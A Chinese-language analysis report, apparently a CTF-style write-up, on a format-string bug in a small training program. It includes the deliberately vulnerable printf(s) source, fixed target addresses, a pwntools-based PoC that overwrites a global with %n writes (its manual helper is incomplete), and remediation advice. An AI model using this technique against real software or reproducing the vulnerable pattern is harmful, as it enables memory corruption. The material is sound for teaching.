# overwrite 格式化字符串漏洞分析报告

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| 目标程序 | overwrite |
| 架构 | i386 (32位) |
| 漏洞类型 | 格式化字符串漏洞 - 任意地址写 |
| 安全保护 | Partial RELRO, No Canary, NX, No PIE |
| 危害等级 | 高危 |
| 利用难度 | 中等 |

## 2. 漏洞概述

### 2.1 漏洞描述

程序使用scanf读取用户输入，然后直接传递给`printf`函数。可以利用格式化字符串的`%n`功能实现任意地址写入。

### 2.2 源代码分析

```c
#include <stdio.h>
int a = 123, b = 456;
int main() {
  int c = 789;
  char s[100];
  printf("%p\n", &c);
  scanf("%s", s);
  printf(s);  // 漏洞点
  if (c == 16) {
    puts("modified c.");
  } else if (a == 2) {
    puts("modified a for a small number.");
  } else if (b == 0x12345678) {
    puts("modified b for a big number!");
  }
  return 0;
}
```

### 2.3 漏洞成因

程序未对用户输入进行过滤，直接将其作为`printf`的格式字符串参数，且可以使用`%n`实现任意地址写。

## 3. 安全保护分析

| 保护机制 | 状态 | 影响 |
|---------|------|------|
| RELRO | Partial | GOT表可写 |
| Stack Canary | 未启用 | 可直接覆盖返回地址 |
| NX | 启用 | 无法执行栈上代码 |
| PIE | 未启用 | 程序地址固定 |

## 4. 漏洞利用分析

### 4.1 利用方法

程序提供了三个可修改的目标:
1. **修改局部变量c**: 需要先泄露c的地址
2. **修改全局变量a**: 地址固定，写入小值
3. **修改全局变量b**: 地址固定，写入大值

### 4.2 关键地址

| 变量 | 地址 | 目标值 |
|------|------|--------|
| a | 0x0804A024 | 2 |
| b | 0x0804A028 | 0x12345678 |
| c | 栈上(动态) | 16 |

### 4.3 %n写入技术

| 格式符 | 写入大小 | 范围 |
|--------|---------|------|
| %hhn | 1字节 | 0-255 |
| %hn | 2字节 | 0-65535 |
| %n | 4字节 | 0-4294967295 |

### 4.4 分字节写入

对于大数值(如0x12345678)，需要分4次写入:
- addr: 写入0x78
- addr+1: 写入0x56
- addr+2: 写入0x34
- addr+3: 写入0x12

## 5. 漏洞验证

### 5.1 PoC - 修改全局变量b

```python
# 使用fmtstr_payload
payload = fmtstr_payload(6, {0x0804A028: 0x12345678})

# 或手动构造
def fmt_str(offset, size, addr, target):
    payload = ""
    for i in range(4):
        payload += p32(addr + i)
    prev = len(payload)
    for i in range(4):
        payload += fmt(prev, (target >> (i * 8)) & 0xff, offset + i)
        prev = (target >> (i * 8)) & 0xff
    return payload
```

### 5.2 预期结果

程序输出"modified b for a big number!"。

## 6. fmtstr_payload使用

### 6.1 基本用法

```python
payload = fmtstr_payload(offset, {addr: value})
```

### 6.2 参数说明

- `offset`: 格式化字符串在栈上的偏移
- `{addr: value}`: 地址和要写入的值的字典
- `written`: 已写入的字节数(可选)
- `write_size`: 写入大小('byte', 'short', 'int')

## 7. 影响范围

- 可以修改任意可写内存地址
- 可以修改GOT表实现函数劫持
- 可以修改全局变量影响程序逻辑

## 8. 修复建议

### 8.1 代码修复

```c
// 修复前
printf(s);

// 修复后
printf("%s", s);
```

### 8.2 禁用%n

某些系统可以通过编译选项或运行时配置禁用`%n`格式符。

### 8.3 编译选项

```bash
# 启用Full RELRO
gcc -Wl,-z,relro,-z,now -o overwrite overwrite.c
```

## 9. 参考资料

- [CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html)
- [pwntools fmtstr_payload](https://pwntools.readthedocs.io/en/stable/fmtstr.html)
